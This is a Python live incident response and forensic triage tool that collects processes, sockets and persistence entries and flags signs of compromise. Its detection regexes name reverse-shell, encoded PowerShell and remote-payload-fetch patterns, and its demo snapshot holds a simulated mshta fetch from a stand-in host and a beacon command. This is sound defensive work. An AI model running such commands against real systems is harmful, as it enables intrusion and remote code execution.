#!/usr/bin/env python3
# Copyright (c) 2026 Alexandru Iosif Mocanu (Sonelu). All rights reserved.
"""
Live Incident Response & Volatile Artifact Collector v2.0 (Blue Team - Live IR & Digital Forensics)

Combines five read-only volatile host triage & forensic preservation engines in one tool:
  1. System & Session Context Collector:
     Captures hostname, OS build/kernel, UTC timestamp, local network interfaces, privilege
     context (Admin/root), and active logged-in sessions.
  2. Active Network Sockets & C2 Analyzer:
     Collects live ESTABLISHED and LISTEN TCP/UDP connections (netstat -ano on Windows;
     ss -tunap or native /proc/net/tcp on Linux), correlates PIDs to binaries, and flags
     outbound C2 or reverse-shell ports.
  3. Running Process & LOLBin / Temp-Path Anomaly Hunter:
     Enumerates active processes and full command lines, flagging binaries executing from
     staging directories (/tmp, /dev/shm, Users\\Public, AppData\\Local\\Temp) and encoded
     or Living-off-the-Land (LOLBin) execution patterns.
  4. Persistence & Autostart Mechanism Auditor:
     Inspects Windows Registry Run/RunOnce keys (native winreg), Startup folders, and
     non-Microsoft Scheduled Tasks, or Linux crontabs, systemd units, and SSH authorized_keys.
  5. Forensic Chain-of-Custody Snapshot & Bundle Exporter (-o, --bundle):
     Computes a SHA-256 integrity hash over the collected artifact JSON and exports JSON,
     Markdown, or a self-contained .zip triage bundle with SHA256SUMS.txt.

MITRE ATT&CK: T1049 (System Network Connections Discovery), T1057 (Process Discovery),
              T1059 (Command & Scripting Interpreter), T1218 (System Binary Proxy Execution),
              T1547.001 (Registry Run Keys / Startup), T1053 (Scheduled Task / Cron),
              T1098.004 (SSH Authorized Keys)

Read-only forensic collection. Uses only the Python standard library.
"""

import argparse
import csv
import getpass
import hashlib
import io
import json
import os
import platform
import re
import socket
import subprocess
import sys
import zipfile
from datetime import datetime, timezone
from pathlib import Path

BANNER = r"""
                   :                                                           
           .      t#,      L.                      ,;                   :      
          ;W     ;##W.     EW:        ,ft        f#i              i     Ef     
         f#E    :#L:WE     E##;       t#E      .E#t              LE     E#t    
       .E#f    .KG  ,#D    E###t      t#E     i#W,              L#E     E#t    
      iWW;     EE    ;#f   E#fE#f     t#E    L#D.              G#W.     E#t    
     L##Lffi  f#.     t#i  E#t D#G    t#E  :K#Wfff;           D#K.      E#t fi 
    tLLG##L   :#G     GK   E#t  f#E.  t#E  i##WLLLLt         E#K.       E#t L#j
      ,W#i     ;#L   LW.   E#t   t#K: t#E   .E#L           .E#E.        E#t L#L
     j#E.       t#f f#:    E#t    ;#W,t#E     f#E:        .K#E          E#tf#E:
   .D#j          f#D#;     E#t     :K#D#E      ,WW;      .K#D           E###f  
  ,WK,            G#t      E#t      .E##E       .D#;    .W#G            E#K,   
  EG.              t       ..         G#E         tt   :W##########Wt   EL     
  ,                                    fE              :,,,,,,,,,,,,,.  :      
                                        ,                                      
          [ Live Incident Response & Volatile Artifact Collector v2.0 ]
"""

SUSPICIOUS_C2_PORTS = {4444, 1337, 5555, 6666, 7777, 8888, 9001, 9999, 12345, 31337}

TEMP_STAGING_MARKERS = (
    "\\appdata\\local\\temp\\",
    "\\users\\public\\",
    "\\windows\\temp\\",
    "/tmp/",
    "/dev/shm/",
    "/var/tmp/",
)

LOLBIN_CMD_PATTERNS: list[tuple[str, str, str, re.Pattern[str]]] = [
    (
        "CRITICAL",
        "T1059.001",
        "Encoded PowerShell Execution",
        re.compile(r"powershell(?:\.exe)?\b.*(?:\s-(?:e|en|enc|encodedcommand)\s|frombase64string|iex\s*\(|downloadstring)", re.I),
    ),
    (
        "CRITICAL",
        "T1059.004",
        "Reverse Shell / Interactive Pipe Execution",
        re.compile(r"(?:bash\s+-i\s+>&\s*/dev/tcp/|nc(?:at)?\b.*\s-e\s+(?:/bin/(?:ba)?sh|cmd)|(?:curl|wget)\b.*\|\s*(?:ba)?sh\b)", re.I),
    ),
    (
        "HIGH",
        "T1218.005",
        "Suspicious MSHTA / Script Proxy Execution",
        re.compile(r"\b(?:mshta|regsvr32|rundll32|wscript|cscript)(?:\.exe)?\b.*(?:https?://|javascript:|vbscript:|scrobj\.dll|\.hta\b)", re.I),
    ),
    (
        "HIGH",
        "T1105",
        "Certutil / Bitsadmin Remote Payload Fetch",
        re.compile(r"\b(?:certutil(?:\.exe)?\b.*-urlcache|bitsadmin(?:\.exe)?\b.*/transfer)", re.I),
    ),
]

PERSISTENCE_SUSP_RE = re.compile(
    r"(?:powershell|cmd\.exe\s+/c|mshta|wscript|cscript|regsvr32|certutil|curl\s|wget\s|bash\s+-c|\\users\\public\\|\\temp\\|/tmp/|/dev/shm/)",
    re.I,
)


def defang_text(text: str) -> str:
    """Defangs http/https URLs for safe SOC terminal & report display."""
    if not text:
        return ""
    return re.sub(r"https?://", lambda m: m.group(0).replace("http", "hxxp"), text, flags=re.I)


def _run_cmd(cmd: list[str], timeout: float = 8.0) -> str:
    """Executes a read-only system query command safely and returns stdout."""
    try:
        proc = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0) if os.name == "nt" else 0,
        )
        return proc.stdout or ""
    except Exception:
        return ""


def _is_elevated() -> bool:
    """Checks whether the collector is running with Administrator / root privileges."""
    try:
        if os.name == "nt":
            import ctypes

            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


def _is_private_or_loopback(ip: str) -> bool:
    """Returns True for loopback, unspecified, or RFC 1918 local addresses."""
    clean = ip.strip("[]")
    if clean in ("0.0.0.0", "::", "::1", "*", "") or clean.startswith(("127.", "10.", "192.168.", "fe80:")):
        return True
    if clean.startswith("172."):
        parts = clean.split(".")
        if len(parts) == 4 and parts[1].isdigit() and 16 <= int(parts[1]) <= 31:
            return True
    return False


# ---------------------------------------------------------------------------
# 1. System & Session Collector
# ---------------------------------------------------------------------------
def collect_system_info() -> dict:
    """Collects host identity, OS details, local IPs, and active logged-in sessions."""
    hostname = socket.gethostname()
    local_ips: list[str] = []
    try:
        for info in socket.getaddrinfo(hostname, None):
            ip = info[4][0]
            if ip not in local_ips and not ip.startswith("fe80:"):
                local_ips.append(ip)
    except Exception:
        pass
    if not local_ips:
        local_ips = ["127.0.0.1"]

    sessions: list[str] = []
    if os.name == "nt":
        raw = _run_cmd(["query", "user"], timeout=4.0)
        for line in raw.splitlines()[1:]:
            if line.strip():
                sessions.append(" ".join(line.split()[:4]))
    else:
        raw = _run_cmd(["who"], timeout=4.0)
        for line in raw.splitlines():
            if line.strip():
                sessions.append(" ".join(line.split()[:4]))

    return {
        "hostname": hostname,
        "os": f"{platform.system()} {platform.release()}",
        "os_version": platform.version(),
        "architecture": platform.machine(),
        "current_user": getpass.getuser(),
        "elevated_privileges": _is_elevated(),
        "local_ips": local_ips[:6],
        "logged_in_sessions": sessions[:10] if sessions else [f"{getpass.getuser()} (active)"],
        "collected_utc": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
    }


# ---------------------------------------------------------------------------
# 2. Network Socket Collector (Windows netstat / Linux ss or /proc/net/tcp)
# ---------------------------------------------------------------------------
def _split_host_port(addr: str) -> tuple[str, int]:
    """Splits an IPv4/IPv6 host:port token into (ip, port)."""
    s = addr.strip()
    if s.startswith("[") and "]:" in s:
        h, p = s.rsplit("]:", 1)
        return h.lstrip("["), int(p) if p.isdigit() else 0
    if ":" in s:
        h, p = s.rsplit(":", 1)
        return h, int(p) if p.isdigit() else 0
    return s, 0


def _collect_linux_proc_net() -> list[dict]:
    """Pure Python fallback parser for /proc/net/tcp when ss/netstat are unavailable."""
    conns: list[dict] = []
    states = {
        "01": "ESTABLISHED", "02": "SYN_SENT", "03": "SYN_RECV",
        "06": "TIME_WAIT", "0A": "LISTEN",
    }
    proc_tcp = Path("/proc/net/tcp")
    if not proc_tcp.is_file():
        return conns
    try:
        for line in proc_tcp.read_text(encoding="utf-8", errors="ignore").splitlines()[1:]:
            parts = line.split()
            if len(parts) < 4:
                continue
            st = states.get(parts[3].upper(), "OTHER")
            if st not in ("ESTABLISHED", "LISTEN"):
                continue

            def _hex_to_ip_port(tok: str) -> tuple[str, int]:
                ip_hex, port_hex = tok.split(":")
                ip_bytes = bytes.fromhex(ip_hex)[::-1]
                return socket.inet_ntoa(ip_bytes), int(port_hex, 16)

            lip, lport = _hex_to_ip_port(parts[1])
            rip, rport = _hex_to_ip_port(parts[2])
            conns.append({
                "proto": "TCP",
                "local_ip": lip,
                "local_port": lport,
                "remote_ip": rip,
                "remote_port": rport,
                "state": st,
                "pid": 0,
            })
    except Exception:
        pass
    return conns


def collect_network_connections() -> list[dict]:
    """Collects active ESTABLISHED and LISTEN network sockets with PID correlation."""
    conns: list[dict] = []
    if os.name == "nt":
        raw = _run_cmd(["netstat", "-ano"], timeout=8.0)
        for line in raw.splitlines():
            parts = line.split()
            if len(parts) >= 5 and parts[0].upper() == "TCP":
                state = parts[3].upper()
                if state not in ("ESTABLISHED", "LISTENING", "LISTEN"):
                    continue
                lip, lport = _split_host_port(parts[1])
                rip, rport = _split_host_port(parts[2])
                pid = int(parts[4]) if parts[4].isdigit() else 0
                conns.append({
                    "proto": "TCP",
                    "local_ip": lip,
                    "local_port": lport,
                    "remote_ip": rip,
                    "remote_port": rport,
                    "state": "LISTEN" if state == "LISTENING" else state,
                    "pid": pid,
                })
    else:
        raw = _run_cmd(["ss", "-tunap"], timeout=6.0)
        if raw.strip():
            for line in raw.splitlines()[1:]:
                parts = line.split()
                if len(parts) < 6:
                    continue
                proto = parts[0].upper()
                state = parts[1].upper()
                if state not in ("ESTAB", "ESTABLISHED", "LISTEN"):
                    continue
                lip, lport = _split_host_port(parts[4])
                rip, rport = _split_host_port(parts[5])
                pid_match = re.search(r"pid=(\d+)", line)
                conns.append({
                    "proto": proto,
                    "local_ip": lip,
                    "local_port": lport,
                    "remote_ip": rip,
                    "remote_port": rport,
                    "state": "ESTABLISHED" if state == "ESTAB" else state,
                    "pid": int(pid_match.group(1)) if pid_match else 0,
                })
        else:
            conns = _collect_linux_proc_net()
    return conns


# ---------------------------------------------------------------------------
# 3. Running Process Collector
# ---------------------------------------------------------------------------
def collect_processes() -> list[dict]:
    """Enumerates running processes with PID, name, executable path, and command line."""
    procs: list[dict] = []
    if os.name == "nt":
        ps_cmd = (
            "Get-CimInstance Win32_Process | "
            "Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine | "
            "ConvertTo-Json -Compress"
        )
        raw = _run_cmd(["powershell", "-NoProfile", "-Command", ps_cmd], timeout=12.0)
        if raw.strip():
            try:
                data = json.loads(raw)
                if isinstance(data, dict):
                    data = [data]
                for item in data:
                    procs.append({
                        "pid": int(item.get("ProcessId") or 0),
                        "ppid": int(item.get("ParentProcessId") or 0),
                        "name": str(item.get("Name") or ""),
                        "path": str(item.get("ExecutablePath") or ""),
                        "cmdline": str(item.get("CommandLine") or ""),
                    })
                return procs
            except Exception:
                pass

        # Fallback: tasklist CSV
        raw_csv = _run_cmd(["tasklist", "/FO", "CSV", "/NH"], timeout=6.0)
        for row in csv.reader(io.StringIO(raw_csv)):
            if len(row) >= 2 and row[1].isdigit():
                procs.append({
                    "pid": int(row[1]),
                    "ppid": 0,
                    "name": row[0],
                    "path": "",
                    "cmdline": row[0],
                })
    else:
        proc_root = Path("/proc")
        if proc_root.is_dir():
            for entry in proc_root.iterdir():
                if not entry.name.isdigit():
                    continue
                pid = int(entry.name)
                try:
                    name = (entry / "comm").read_text(encoding="utf-8", errors="ignore").strip()
                    cmd_raw = (entry / "cmdline").read_bytes()
                    cmdline = cmd_raw.replace(b"\x00", b" ").decode("utf-8", errors="replace").strip() or name
                    try:
                        exe_path = os.readlink(entry / "exe")
                    except Exception:
                        exe_path = ""
                    procs.append({
                        "pid": pid,
                        "ppid": 0,
                        "name": name,
                        "path": exe_path,
                        "cmdline": cmdline,
                    })
                except Exception:
                    continue
    return procs


# ---------------------------------------------------------------------------
# 4. Persistence & Autostart Collector
# ---------------------------------------------------------------------------
def collect_persistence(quick: bool = False) -> list[dict]:
    """Audits startup persistence entries across Windows Registry/Tasks or Linux cron/systemd/SSH."""
    entries: list[dict] = []

    if os.name == "nt":
        # 1. Registry Run / RunOnce keys via Python stdlib winreg
        try:
            import winreg

            hives = [
                ("HKCU", winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run"),
                ("HKCU", winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\RunOnce"),
                ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"Software\Microsoft\Windows\CurrentVersion\Run"),
                ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"Software\Microsoft\Windows\CurrentVersion\RunOnce"),
            ]
            for hive_name, hive, subkey in hives:
                try:
                    with winreg.OpenKey(hive, subkey) as key:
                        idx = 0
                        while True:
                            try:
                                name, val, _ = winreg.EnumValue(key, idx)
                                entries.append({
                                    "mechanism": "Registry Run Key",
                                    "location": f"{hive_name}\\{subkey}\\{name}",
                                    "command": str(val),
                                })
                                idx += 1
                            except OSError:
                                break
                except OSError:
                    continue
        except Exception:
            pass

        # 2. Startup Folders
        startup_dirs = [
            Path(os.environ.get("APPDATA", "")) / r"Microsoft\Windows\Start Menu\Programs\Startup",
            Path(r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"),
        ]
        for sdir in startup_dirs:
            if sdir.is_dir():
                for item in sdir.iterdir():
                    if item.name.lower() == "desktop.ini":
                        continue
                    entries.append({
                        "mechanism": "Startup Folder",
                        "location": str(sdir),
                        "command": str(item),
                    })

        # 3. Non-Microsoft Scheduled Tasks (skipped in --quick mode)
        if not quick:
            raw = _run_cmd(["schtasks", "/Query", "/FO", "CSV", "/V"], timeout=10.0)
            if raw.strip():
                reader = csv.DictReader(io.StringIO(raw))
                seen_tasks: set[str] = set()
                for row in reader:
                    tname = (row.get("TaskName") or "").strip()
                    cmd = (row.get("Task To Run") or "").strip()
                    status = (row.get("Status") or "").strip()
                    if not tname or tname.startswith("\\Microsoft\\") or not cmd or cmd == "COM handler":
                        continue
                    if status.lower() == "disabled" or tname in seen_tasks:
                        continue
                    seen_tasks.add(tname)
                    entries.append({
                        "mechanism": "Scheduled Task",
                        "location": tname,
                        "command": cmd,
                    })
                    if len(seen_tasks) >= 25:
                        break
    else:
        # 1. System & User Crontabs
        cron_files = [Path("/etc/crontab")]
        cron_d = Path("/etc/cron.d")
        if cron_d.is_dir():
            cron_files.extend(p for p in cron_d.iterdir() if p.is_file())
        for cf in cron_files:
            if cf.is_file():
                try:
                    for line in cf.read_text(encoding="utf-8", errors="ignore").splitlines():
                        s = line.strip()
                        if s and not s.startswith("#") and "=" not in s.split()[0]:
                            entries.append({"mechanism": "Cron Job", "location": str(cf), "command": s})
                except Exception:
                    continue

        user_cron = _run_cmd(["crontab", "-l"], timeout=4.0)
        for line in user_cron.splitlines():
            s = line.strip()
            if s and not s.startswith("#"):
                entries.append({"mechanism": "User Crontab", "location": "crontab -l", "command": s})

        # 2. Custom Systemd Services
        sysd = Path("/etc/systemd/system")
        if sysd.is_dir():
            for unit in list(sysd.glob("*.service"))[:25]:
                try:
                    for line in unit.read_text(encoding="utf-8", errors="ignore").splitlines():
                        if line.strip().startswith("ExecStart="):
                            entries.append({
                                "mechanism": "Systemd Service",
                                "location": str(unit),
                                "command": line.strip().split("=", 1)[1],
                            })
                            break
                except Exception:
                    continue

        # 3. SSH Authorized Keys
        auth_keys = Path.home() / ".ssh" / "authorized_keys"
        if auth_keys.is_file():
            try:
                keys = [l.strip() for l in auth_keys.read_text(encoding="utf-8", errors="ignore").splitlines() if l.strip() and not l.strip().startswith("#")]
                for idx, k in enumerate(keys[:10], 1):
                    comment = k.split()[-1] if len(k.split()) >= 3 else f"key #{idx}"
                    entries.append({
                        "mechanism": "SSH Authorized Key",
                        "location": str(auth_keys),
                        "command": f"{k.split()[0]} ... {comment}",
                    })
            except Exception:
                pass

    return entries


# ---------------------------------------------------------------------------
# 5. Heuristic Triage Engine & Forensic Chain-of-Custody Hashing
# ---------------------------------------------------------------------------
def analyze_snapshot(snapshot: dict) -> list[dict]:
    """Applies behavioral, network, and persistence IR heuristics to a host snapshot."""
    alerts: list[dict] = []
    my_pid = os.getpid()
    proc_by_pid = {p["pid"]: p for p in snapshot.get("processes", []) if p.get("pid")}

    # 1. Process Command-Line & Temp Execution Heuristics
    for p in snapshot.get("processes", []):
        pid = p.get("pid", 0)
        if pid == my_pid:
            continue
        name = p.get("name", "unknown")
        exe_path = p.get("path", "")
        cmdline = p.get("cmdline", "")
        low_path = exe_path.lower()

        # Skip our own collector invocation
        if "live_ir.py" in cmdline.lower():
            continue

        # Check LOLBin / Encoded command lines
        for sev, mitre, title, pattern in LOLBIN_CMD_PATTERNS:
            if cmdline and pattern.search(cmdline):
                alerts.append({
                    "severity": sev,
                    "mitre": mitre,
                    "category": "Process",
                    "title": f"{title} (PID {pid} - {name})",
                    "detail": defang_text(cmdline[:160]),
                })
                break

        # Check execution directly from temp / staging folders
        if low_path and any(marker in low_path for marker in TEMP_STAGING_MARKERS):
            alerts.append({
                "severity": "HIGH",
                "mitre": "T1057",
                "category": "Process",
                "title": f"Binary Running from Temp/Public Staging Path (PID {pid})",
                "detail": exe_path,
            })

    # 2. Network Socket C2 & Backdoor Port Heuristics
    for c in snapshot.get("network", []):
        rport = c.get("remote_port", 0)
        lport = c.get("local_port", 0)
        rip = c.get("remote_ip", "")
        state = c.get("state", "")
        pid = c.get("pid", 0)
        pname = proc_by_pid.get(pid, {}).get("name", f"PID {pid}" if pid else "unknown")

        if state == "ESTABLISHED" and rport in SUSPICIOUS_C2_PORTS and not _is_private_or_loopback(rip):
            alerts.append({
                "severity": "CRITICAL",
                "mitre": "T1049 / T1071",
                "category": "Network",
                "title": f"Suspicious Outbound C2 Socket ({pname}, PID {pid})",
                "detail": f"{c['local_ip']}:{lport} -> {rip}:{rport} ({state})",
            })
        elif state == "LISTEN" and lport in {4444, 1337, 31337}:
            alerts.append({
                "severity": "HIGH",
                "mitre": "T1049",
                "category": "Network",
                "title": f"Suspicious Backdoor Listener Port {lport} ({pname}, PID {pid})",
                "detail": f"Listening on {c['local_ip']}:{lport}",
            })

    # 3. Persistence Anomalies
    for per in snapshot.get("persistence", []):
        cmd = per.get("command", "")
        if PERSISTENCE_SUSP_RE.search(cmd):
            mech = per.get("mechanism", "Persistence")
            mitre = "T1053" if "Task" in mech or "Cron" in mech else "T1547.001"
            sev = "HIGH" if any(m in cmd.lower() for m in ("\\users\\public\\", "\\temp\\", "/tmp/", "/dev/shm/", "mshta", "-enc")) else "MEDIUM"
            alerts.append({
                "severity": sev,
                "mitre": mitre,
                "category": "Persistence",
                "title": f"Suspicious {mech} Entry",
                "detail": f"{per['location']} -> {defang_text(cmd[:130])}",
            })

    sev_rank = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
    alerts.sort(key=lambda a: (sev_rank.get(a["severity"], 9), a["category"]))
    return alerts


def compute_snapshot_sha256(snapshot: dict) -> str:
    """Computes a canonical SHA-256 chain-of-custody digest over the collected artifacts."""
    canonical = json.dumps(snapshot, sort_keys=True, ensure_ascii=False).encode("utf-8")
    return hashlib.sha256(canonical).hexdigest()


# ---------------------------------------------------------------------------
# 6. Built-In Deterministic --demo Mode
# ---------------------------------------------------------------------------
def build_demo_report() -> dict:
    """Returns a realistic, 100% offline simulated compromised host triage snapshot."""
    snapshot = {
        "system": {
            "hostname": "WS-FINANCE-04",
            "os": "Windows 11 Enterprise",
            "os_version": "10.0.22631",
            "architecture": "AMD64",
            "current_user": "j.smith",
            "elevated_privileges": True,
            "local_ips": ["10.10.24.15"],
            "logged_in_sessions": ["j.smith (console)", "svc_backup (rdp-tcp#2)"],
            "collected_utc": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
        },
        "processes": [
            {
                "pid": 4812,
                "ppid": 2190,
                "name": "powershell.exe",
                "path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "cmdline": "powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ATgBlAHQALgBTAG8AYwBrAGUAdABzAA==",
            },
            {
                "pid": 6104,
                "ppid": 4812,
                "name": "svchost_update.exe",
                "path": r"C:\Users\Public\Downloads\svchost_update.exe",
                "cmdline": r"C:\Users\Public\Downloads\svchost_update.exe --beacon 203.0.113.42",
            },
        ],
        "network": [
            {
                "proto": "TCP",
                "local_ip": "10.10.24.15",
                "local_port": 51422,
                "remote_ip": "203.0.113.42",
                "remote_port": 4444,
                "state": "ESTABLISHED",
                "pid": 4812,
            },
            {
                "proto": "TCP",
                "local_ip": "0.0.0.0",
                "local_port": 1337,
                "remote_ip": "0.0.0.0",
                "remote_port": 0,
                "state": "LISTEN",
                "pid": 6104,
            },
        ],
        "persistence": [
            {
                "mechanism": "Registry Run Key",
                "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdater",
                "command": r"C:\Users\Public\Downloads\svchost_update.exe",
            },
            {
                "mechanism": "Scheduled Task",
                "location": r"\SystemHealthSync",
                "command": "mshta.exe http://198.51.100.77/stage.hta",
            },
        ],
    }

    alerts = analyze_snapshot(snapshot)
    digest = compute_snapshot_sha256(snapshot)
    return {
        "mode": "DEMO (Simulated Compromised Host)",
        "system": snapshot["system"],
        "counts": {
            "processes": 142,
            "network_sockets": 18,
            "persistence_entries": 7,
            "alerts": len(alerts),
        },
        "alerts": alerts,
        "chain_of_custody_sha256": digest,
        "snapshot": snapshot,
    }


# ---------------------------------------------------------------------------
# 7. Console Report & Forensic Bundle Exporters
# ---------------------------------------------------------------------------
def print_report(report: dict) -> None:
    """Prints a compact, single-screen Live IR Triage report."""
    sys_info = report["system"]
    counts = report["counts"]
    priv = "Administrator/root" if sys_info["elevated_privileges"] else "Standard User"

    print(f"[*] Target Host  : {sys_info['hostname']} ({sys_info['os']} / {sys_info['architecture']}) | User: {sys_info['current_user']} ({priv})")
    print(f"[*] Telemetry    : {counts['processes']} Processes | {counts['network_sockets']} Active Sockets | {counts['persistence_entries']} Persistence Entries | IP: {sys_info['local_ips'][0]}")
    print("=" * 84)

    alerts = report["alerts"]
    print(f"\n[🚨 Volatile IR & Persistence Triage Alerts ({len(alerts)} Found)]")
    if not alerts:
        print("  ✅ No high-risk LOLBins, temp-path binaries, C2 sockets, or suspicious persistence detected.")
    else:
        for a in alerts[:8]:
            badge = f"[{a['severity']}]"
            print(f"  • {badge:<10} ({a['mitre']:<13}) {a['title']}")
            print(f"               └─ {a['detail']}")
        if len(alerts) > 8:
            print(f"  • ... (+{len(alerts) - 8} additional alerts exported in full report)")

    # Brief active sessions summary
    sessions_str = ", ".join(sys_info.get("logged_in_sessions", [])[:3])
    print(f"\n[👤 Active Sessions]  {sessions_str}")
    print(f"[🔐 Chain of Custody] SHA-256: {report['chain_of_custody_sha256']}")

    if any(a["severity"] == "CRITICAL" for a in alerts):
        verdict = "CRITICAL - ACTIVE COMPROMISE INDICATORS DETECTED"
    elif any(a["severity"] == "HIGH" for a in alerts):
        verdict = "HIGH - SUSPICIOUS ARTIFACTS REQUIRE INVESTIGATION"
    elif alerts:
        verdict = "MEDIUM - REVIEW FLAGGED PERSISTENCE / RUNTIME ITEMS"
    else:
        verdict = "CLEAN - NO IMMEDIATE COMPROMISE INDICATORS"

    print("\n" + "=" * 84)
    print(f"[!] VERDICT : {verdict} ({len(alerts)} Alert(s))")
    print("=" * 84)


def export_markdown(report: dict) -> str:
    """Generates a Markdown IR triage report for SOC ticketing and handoff."""
    s = report["system"]
    c = report["counts"]
    lines = [
        "# 🔵 Live Incident Response & Volatile Artifact Triage Report",
        "",
        f"- **Host:** `{s['hostname']}` (`{s['os']}` / `{s['architecture']}`)",
        f"- **Collected (UTC):** `{s['collected_utc']}`",
        f"- **Collector User:** `{s['current_user']}` (Elevated: `{s['elevated_privileges']}`)",
        f"- **Local IPs:** `{', '.join(s['local_ips'])}`",
        f"- **Counts:** `{c['processes']}` Processes | `{c['network_sockets']}` Sockets | `{c['persistence_entries']}` Persistence Entries",
        f"- **Chain of Custody (`SHA-256`):** `{report['chain_of_custody_sha256']}`",
        "",
        "## Triage Alerts",
        "",
    ]
    if not report["alerts"]:
        lines.append("No high-risk compromise indicators detected.")
    else:
        lines.extend([
            "| Severity | MITRE ATT&CK | Category | Finding | Evidence |",
            "|---|---|---|---|---|",
        ])
        for a in report["alerts"]:
            lines.append(
                f"| **{a['severity']}** | `{a['mitre']}` | {a['category']} | {a['title']} | `{a['detail']}` |"
            )
    return "\n".join(lines) + "\n"


def export_forensic_bundle(report: dict, zip_path: Path) -> None:
    """Creates a self-contained .zip forensic evidence bundle with SHA256SUMS.txt."""
    report_json = json.dumps(report, indent=2, ensure_ascii=False).encode("utf-8")
    summary_md = export_markdown(report).encode("utf-8")
    json_hash = hashlib.sha256(report_json).hexdigest()
    md_hash = hashlib.sha256(summary_md).hexdigest()
    checksums = (
        f"{json_hash}  triage_report.json\n"
        f"{md_hash}  summary.md\n"
    ).encode("utf-8")

    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("triage_report.json", report_json)
        zf.writestr("summary.md", summary_md)
        zf.writestr("SHA256SUMS.txt", checksums)


# ---------------------------------------------------------------------------
# 8. CLI Entry Point
# ---------------------------------------------------------------------------
def main() -> None:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8")

    parser = argparse.ArgumentParser(
        description="Live Incident Response & Volatile Artifact Collector v2.0 (Windows & Linux)"
    )
    parser.add_argument("--quick", action="store_true", help="Skip slower scheduled-task checks for rapid <2s triage")
    parser.add_argument("--no-network", action="store_true", help="Skip active network socket collection")
    parser.add_argument("--no-persistence", action="store_true", help="Skip startup/persistence auditing")
    parser.add_argument("-o", "--output", help="Export full triage report to JSON (.json) or Markdown (.md)")
    parser.add_argument("--bundle", help="Export a SHA-256 verified forensic evidence bundle (.zip)")
    parser.add_argument("--demo", action="store_true", help="Run built-in offline simulated incident triage demo")
    args = parser.parse_args()

    if args.demo:
        report = build_demo_report()
    else:
        sys_info = collect_system_info()
        processes = collect_processes()
        network = [] if args.no_network else collect_network_connections()
        persistence = [] if args.no_persistence else collect_persistence(quick=args.quick)

        snapshot = {
            "system": sys_info,
            "processes": processes,
            "network": network,
            "persistence": persistence,
        }
        alerts = analyze_snapshot(snapshot)
        digest = compute_snapshot_sha256(snapshot)
        report = {
            "mode": "LIVE HOST TRIAGE",
            "system": sys_info,
            "counts": {
                "processes": len(processes),
                "network_sockets": len(network),
                "persistence_entries": len(persistence),
                "alerts": len(alerts),
            },
            "alerts": alerts,
            "chain_of_custody_sha256": digest,
            "snapshot": snapshot,
        }

    print_report(report)

    if args.output:
        out_path = Path(args.output)
        if out_path.suffix.lower() == ".md":
            out_path.write_text(export_markdown(report), encoding="utf-8")
        else:
            out_path.write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8")
        print(f"[+] Exported IR triage report to {out_path}")

    if args.bundle:
        bundle_path = Path(args.bundle)
        if bundle_path.suffix.lower() != ".zip":
            bundle_path = bundle_path.with_suffix(".zip")
        export_forensic_bundle(report, bundle_path)
        print(f"[+] Created SHA-256 verified forensic triage bundle: {bundle_path}")


if __name__ == "__main__":
    main()
